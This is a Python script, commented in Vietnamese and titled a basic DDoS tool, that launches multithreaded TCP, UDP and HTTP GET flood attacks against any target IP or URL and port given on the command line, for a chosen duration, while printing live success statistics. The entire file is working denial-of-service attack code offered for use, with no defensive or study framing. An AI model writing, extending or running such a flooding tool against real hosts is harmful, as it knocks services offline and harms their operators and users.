import socket
import threading
import time
import sys
import random
import string
from argparse import ArgumentParser

# Biến toàn cầu để theo dõi thống kê
stats = {
    'requests_sent': 0,
    'requests_failed': 0,
    'start_time': 0,
    'running': False,
    'lock': threading.Lock()
}

def generate_random_data(size):
    """Tạo dữ liệu ngẫu nhiên cho packet"""
    return ''.join(random.choices(string.ascii_letters + string.digits, k=size))

def tcp_flood(target, port, duration, thread_id):
    """TCP Flood Attack"""
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    end_time = time.time() + duration
    
    while time.time() < end_time and stats['running']:
        try:
            client.connect((target, port))
            client.send(generate_random_data(1024).encode())
            client.close()
            
            with stats['lock']:
                stats['requests_sent'] += 1
                
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        except:
            with stats['lock']:
                stats['requests_failed'] += 1
            try:
                client.close()
            except:
                pass
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

def udp_flood(target, port, duration, thread_id):
    """UDP Flood Attack"""
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    end_time = time.time() + duration
    
    while time.time() < end_time and stats['running']:
        try:
            client.sendto(generate_random_data(1024).encode(), (target, port))
            with stats['lock']:
                stats['requests_sent'] += 1
        except:
            with stats['lock']:
                stats['requests_failed'] += 1

def http_flood(target, port, duration, thread_id):
    """HTTP Flood Attack"""
    end_time = time.time() + duration
    
    while time.time() < end_time and stats['running']:
        try:
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            client.connect((target, port))
            
            # Tạo request HTTP GET cơ bản
            request = f"GET / HTTP/1.1\r\nHost: {target}\r\nConnection: close\r\n\r\n"
            client.send(request.encode())
            client.close()
            
            with stats['lock']:
                stats['requests_sent'] += 1
        except:
            with stats['lock']:
                stats['requests_failed'] += 1

def stats_monitor():
    """Hiển thị thống kê theo từng giây"""
    last_sent = 0
    last_failed = 0
    last_time = stats['start_time']
    
    while stats['running']:
        current_time = time.time()
        elapsed = current_time - stats['start_time']
        
        with stats['lock']:
            current_sent = stats['requests_sent']
            current_failed = stats['requests_failed']
        
        sent_per_sec = current_sent - last_sent
        failed_per_sec = current_failed - last_failed
        
        # Tính toán tỷ lệ thành công
        total_requests = current_sent + current_failed
        success_rate = 0
        if total_requests > 0:
            success_rate = (current_sent / total_requests) * 100
        
        # Xóa dòng trước và hiển thị thông tin mới
        sys.stdout.write("\r" + " " * 80 + "\r")  # Xóa dòng
        sys.stdout.write(f"Thời gian: {elapsed:.1f}s | Gửi: {sent_per_sec}/s | Thất bại: {failed_per_sec}/s | Tổng thành công: {current_sent} | Tổng thất bại: {current_failed} | Tỷ lệ thành công: {success_rate:.1f}%")
        sys.stdout.flush()
        
        last_sent = current_sent
        last_failed = current_failed
        time.sleep(1)
    
    # Hiển thị thống kê cuối cùng
    elapsed = time.time() - stats['start_time']
    with stats['lock']:
        final_sent = stats['requests_sent']
        final_failed = stats['requests_failed']
    
    total_requests = final_sent + final_failed
    success_rate = 0
    if total_requests > 0:
        success_rate = (final_sent / total_requests) * 100
    
    avg_per_sec = 0
    if elapsed > 0:
        avg_per_sec = final_sent / elapsed
    
    print("\n" + "="*60)
    print("THỐNG KÊ CUỐI CÙNG")
    print("="*60)
    print(f"Thời gian chạy: {elapsed:.1f} giây")
    print(f"Tổng yêu cầu gửi: {final_sent}")
    print(f"Tổng yêu cầu thất bại: {final_failed}")
    print(f"Tỷ lệ thành công: {success_rate:.1f}%")
    print(f"Tốc độ trung bình: {avg_per_sec:.1f} yêu cầu/giây")
    print("="*60)

def main():
    parser = ArgumentParser(description="DDOS Tool Cơ Bản")
    parser.add_argument("-u", "--url", required=True, help="URL hoặc IP mục tiêu")
    parser.add_argument("-p", "--port", type=int, required=True, help="Cổng mục tiêu")
    parser.add_argument("-t", "--threads", type=int, default=50, help="Số lượng luồng (mặc định: 50)")
    parser.add_argument("-d", "--duration", type=int, default=60, help="Thời gian tấn công tính bằng giây (mặc định: 60)")
    parser.add_argument("-m", "--method", choices=["tcp", "udp", "http"], default="tcp", 
                        help="Phương thức tấn công: tcp, udp, http (mặc định: tcp)")
    
    args = parser.parse_args()
    
    target = args.url
    port = args.port
    threads = args.threads
    duration = args.duration
    method = args.method.lower()
    
    # Reset thống kê
    stats['requests_sent'] = 0
    stats['requests_failed'] = 0
    stats['start_time'] = time.time()
    stats['running'] = True
    
    print(f"Bắt đầu tấn công {method} đến {target}:{port} với {threads} luồng trong {duration} giây...")
    print("Thống kê theo thời gian thực:")
    
    # Bắt đầu luồng giám sát thống kê
    monitor_thread = threading.Thread(target=stats_monitor)
    monitor_thread.daemon = True
    monitor_thread.start()
    
    # Tạo và bắt đầu các luồng tấn công
    thread_list = []
    for i in range(threads):
        if method == "tcp":
            thread = threading.Thread(target=tcp_flood, args=(target, port, duration, i))
        elif method == "udp":
            thread = threading.Thread(target=udp_flood, args=(target, port, duration, i))
        elif method == "http":
            thread = threading.Thread(target=http_flood, args=(target, port, duration, i))
        
        thread_list.append(thread)
        thread.start()
    
    # Chờ tất cả các luồng hoàn thành
    for thread in thread_list:
        thread.join()
    
    # Dừng giám sát và hiển thị thống kê cuối cùng
    stats['running'] = False
    time.sleep(1.1)  # Đảm bảo luồng giám sát có thời gian hiển thị thống kê cuối cùng

if __name__ == "__main__":
    main()